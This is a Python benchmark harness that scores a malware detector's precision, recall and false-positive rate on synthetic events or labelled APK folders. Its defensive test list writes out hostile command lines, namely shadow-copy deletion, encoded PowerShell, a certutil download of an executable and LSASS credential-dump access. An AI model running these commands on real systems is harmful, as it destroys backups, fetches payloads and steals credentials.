"""Detection & false-positive benchmark harness.

Supports:
  1. Synthetic built-in self-check (default — NEVER cite synthetic numbers as real-world accuracy)
  2. External labelled APK corpora:
       python scripts/benchmark.py --malicious-dir D:\\corpus\\mal --benign-dir D:\\corpus\\benign
         --out report.json
"""

from __future__ import annotations

import argparse
import json
import sys
import time
from pathlib import Path
from typing import Any

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from rakshak.apk.runner import analyse_isolated  # noqa: E402
from rakshak.detection import Detector  # noqa: E402
from rakshak.models import Event, Kind  # noqa: E402

MALICIOUS = [
    Event(Kind.PROCESS_START, "bench", "vss", {"cmdline": "vssadmin delete shadows /all"}),
    Event(Kind.PROCESS_START, "bench", "ps", {"cmdline": "powershell -enc SQBFAFgAKAAxACkA"}),
    Event(Kind.PROCESS_START, "bench", "pwsh", {"cmdline": "pwsh.exe -enc SQBFAFgAKAAxACkA"}),
    Event(Kind.PROCESS_START, "bench", "dl", {"cmdline": "certutil -urlcache -f https://x/a.exe"}),
    Event(Kind.PROCESS_START, "bench", "off",
          {"name": "cmd.exe", "parent": "winword.exe", "cmdline": "cmd.exe /c whoami"}),
    Event(Kind.FILE_NEW, "bench", "dbl", {"path": r"C:\Users\a\Downloads\invoice.pdf.exe"}),
    Event(Kind.FILE_CANARY, "bench", "canary", {"path": r"C:\Users\a\Documents\decoy.xlsx"}),
    Event(Kind.PROCESS_ACCESS, "bench", "lsass",
          {"process": "dump.exe", "target_image": r"C:\Windows\System32\lsass.exe",
           "granted_access": "0x1010"}),
]
BENIGN = [
    Event(Kind.PROCESS_START, "bench", "np",
          {"name": "notepad.exe", "parent": "explorer.exe", "cmdline": "notepad.exe notes.txt"}),
    Event(Kind.PROCESS_START, "bench", "chr",
          {"name": "chrome.exe", "parent": "explorer.exe", "cmdline": "chrome.exe https://ok"}),
    Event(Kind.PROCESS_START, "bench", "py",
          {"name": "python.exe", "parent": "cmd.exe", "cmdline": "python.exe -m pytest"}),
    Event(Kind.FILE_NEW, "bench", "pdf", {"path": r"C:\Users\a\Downloads\report.pdf"}),
    Event(Kind.FILE_NEW, "bench", "zip", {"path": r"C:\Users\a\Downloads\photos.zip"}),
    Event(Kind.NETWORK_CONNECT, "bench", "web",
          {"ip": "93.184.216.34", "port": 443, "process": "chrome.exe"}),
]


def _score_metrics(tp: int, fn: int, fp: int, tn: int) -> dict[str, float]:
    precision = tp / (tp + fp) if (tp + fp) else 0.0
    recall = tp / (tp + fn) if (tp + fn) else 0.0
    f1 = (2 * precision * recall / (precision + recall)) if (precision + recall) else 0.0
    fpr = fp / (fp + tn) if (fp + tn) else 0.0
    return {
        "precision": round(precision, 4),
        "recall": round(recall, 4),
        "f1": round(f1, 4),
        "fpr": round(fpr, 4),
    }


def _eval_apk_corpus(mal_dir: Path, ben_dir: Path, threshold: int) -> dict[str, Any]:
    tp = fn = fp = tn = 0
    errors: list[dict[str, str]] = []
    details: list[dict[str, Any]] = []
    t0 = time.perf_counter()
    for label, folder in (("malicious", mal_dir), ("benign", ben_dir)):
        for apk in sorted(folder.rglob("*.apk")):
            s0 = time.perf_counter()
            try:
                report = analyse_isolated(apk, {}, timeout=120)
                score = int(report.get("threat_score", 0))
                pred = score >= threshold
                if label == "malicious":
                    tp += int(pred)
                    fn += int(not pred)
                else:
                    fp += int(pred)
                    tn += int(not pred)
                details.append({
                    "file": apk.name, "label": label, "threat_score": score,
                    "predicted_malicious": pred,
                    "elapsed_ms": round((time.perf_counter() - s0) * 1000, 1),
                })
            except Exception as err:
                errors.append({"file": apk.name, "label": label, "error": str(err)})
    return {
        "mode": "external_apk_corpus",
        "threshold": threshold,
        "tp": tp, "fn": fn, "fp": fp, "tn": tn,
        **_score_metrics(tp, fn, fp, tn),
        "errors": errors,
        "elapsed_s": round(time.perf_counter() - t0, 2),
        "files": details,
    }


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--malicious-dir", type=Path, help="Folder of real malicious .apk samples")
    parser.add_argument("--benign-dir", type=Path, help="Folder of real benign .apk samples")
    parser.add_argument("--threshold", type=int, default=70, help="Threat score threshold")
    parser.add_argument("--out", type=Path, help="Optional JSON output path")
    args = parser.parse_args()

    if args.malicious_dir and args.benign_dir:
        result = _eval_apk_corpus(args.malicious_dir, args.benign_dir, args.threshold)
        exit_code = 0
    else:
        detector = Detector()
        t0 = time.perf_counter()
        tp = sum(1 for e in MALICIOUS if detector.inspect(e))
        fp = sum(1 for e in BENIGN if detector.inspect(e))
        fn, tn = len(MALICIOUS) - tp, len(BENIGN) - fp
        result = {
            "mode": "synthetic_smoke",
            "disclaimer": "Synthetic corpus only; does not represent real-world accuracy.",
            "tp": tp, "fn": fn, "fp": fp, "tn": tn,
            **_score_metrics(tp, fn, fp, tn),
            "elapsed_ms": round((time.perf_counter() - t0) * 1000, 2),
        }
        exit_code = 0 if tp == len(MALICIOUS) and fp == 0 else 1

    payload = json.dumps(result, indent=2)
    if args.out:
        args.out.write_text(payload, encoding="utf-8")
    print(payload)
    return exit_code


if __name__ == "__main__":
    raise SystemExit(main())
